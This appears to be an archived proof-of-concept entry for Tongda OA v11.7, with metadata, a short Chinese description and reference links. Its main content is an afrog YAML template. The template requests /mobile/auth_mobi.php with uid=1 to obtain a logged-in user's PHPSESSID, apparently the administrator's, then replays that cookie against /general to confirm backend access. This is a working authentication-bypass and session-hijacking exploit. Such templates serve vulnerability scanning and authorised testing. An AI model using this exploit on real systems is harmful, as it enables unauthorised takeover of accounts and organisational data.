---
title: 'tongda-online-user-session-disclosure-login: 通达OA Online User Session Disclosure and Login'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-online-user-session-disclosure-login.yaml
biupoc_url: https://poc.biu.life/ti/QiI2HL3skoBlYzcExo4Hwz7iBgQqed9V9e7uVGcmWHH2U3EF8zaFiktnDYZSq3GDyOaVlMS19xbPZ7pTc7U4jzHEAkU605c8kES23vcONhQM2H5oUhTphKZalHLGTBQWuLLCQxo
references:
- https://github.com/NS-Sp4ce/TongDaOA-Fake-User
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
- https://blog.csdn.net/weixin_42918771/article/details/105823251
- https://y4er.com/posts/tongda-fake-user/
- https://s4e.io/tools/tongda-auth-bypass-detection-scanner
- https://github.com/emadshanab/goby-poc6/blob/master/Tongda-OA-Arbitrary-User-Login-Vulnerability.json
- https://blog.csdn.net/yiiiing/article/details/114397925
- https://l3yx.github.io/2020/04/27/%E9%80%9A%E8%BE%BEOA-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://www.cnblogs.com/BOHB-yunying/p/12833848.html
- https://yoga7xm.top/2020/04/08/tongda/
- https://cloud.tencent.com/developer/article/1937097
- https://blog.mo60.cn/index.php/archives/299.html
- https://s1xhcl.github.io/2021/03/13/%E9%80%9A%E8%BE%BEOA-v11-7-%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
---

# tongda-online-user-session-disclosure-login: 通达OA Online User Session Disclosure and Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QiI2HL3skoBlYzcExo4Hwz7iBgQqed9V9e7uVGcmWHH2U3EF8zaFiktnDYZSq3GDyOaVlMS19xbPZ7pTc7U4jzHEAkU605c8kES23vcONhQM2H5oUhTphKZalHLGTBQWuLLCQxo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA v11.7 中存在某接口查询在线用户，当用户在线时会返回 PHPSESSION使其可登录后台系统

## PoC

```yaml
id: tongda-online-user-session-disclosure-login

info:
    name: 通达OA Online User Session Disclosure and Login
    author: kzaopa(https://github.com/kzaopa)
    severity: high
    verified: true
    description: |
        通达OA v11.7 中存在某接口查询在线用户，当用户在线时会返回 PHPSESSION使其可登录后台系统
    reference:
        - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.7%20auth_mobi.php%20%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html
        - https://www.cnblogs.com/T0uch/p/14475551.html
        - https://s1xhcl.github.io/2021/03/13/%E9%80%9A%E8%BE%BEOA-v11-7-%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/

rules:
    r0:
        request:
            method: GET
            path: /mobile/auth_mobi.php?isAvatar=1&uid=1&P_VER=0
        expression: response.status == 200 && !response.body.bcontains(b'RELOGIN') && response.headers["set-cookie"].icontains("PHPSESSID=")
        output:
            search: '"Set-Cookie: PHPSESSID=(?P<phpsessid>.*?)\n".bsubmatch(response.raw_header)'
            phpsessid: search["phpsessid"]
    r1:
        request:
            method: GET
            path: /general
            headers:
                Cookie: PHPSESSID={{phpsessid}}
            follow_redirects: true
        expression: response.status == 200 && response.body.bcontains(b'loginUser') && response.body.bcontains(b'uid:1') && response.body.bcontains(b'user_id:') && response.body.bcontains(b'user_name:')
        stop_if_match: true

    r00:
        request:
            method: GET
            path: /mobile/auth_mobi.php?isAvatar=1&uid=11121212121212&P_VER=0
        expression: response.body.bcontains(b'RELOGIN') && response.status == 200
expression: (r0() && r1()) || r00()
```

独立文件：[`pocs/2025/2025_tongda-online-user-session-disclosure-login-通达oa-online-user-session-disclosure-and-login.yaml`](../../pocs/2025/2025_tongda-online-user-session-disclosure-login-通达oa-online-user-session-disclosure-and-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-online-user-session-disclosure-login.yaml
- https://github.com/NS-Sp4ce/TongDaOA-Fake-User
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
- https://blog.csdn.net/weixin_42918771/article/details/105823251
- https://y4er.com/posts/tongda-fake-user/
- https://s4e.io/tools/tongda-auth-bypass-detection-scanner
- https://github.com/emadshanab/goby-poc6/blob/master/Tongda-OA-Arbitrary-User-Login-Vulnerability.json
- https://blog.csdn.net/yiiiing/article/details/114397925
- https://l3yx.github.io/2020/04/27/%E9%80%9A%E8%BE%BEOA-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://www.cnblogs.com/BOHB-yunying/p/12833848.html
- https://yoga7xm.top/2020/04/08/tongda/
- https://cloud.tencent.com/developer/article/1937097
- https://blog.mo60.cn/index.php/archives/299.html
- https://s1xhcl.github.io/2021/03/13/%E9%80%9A%E8%BE%BEOA-v11-7-%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
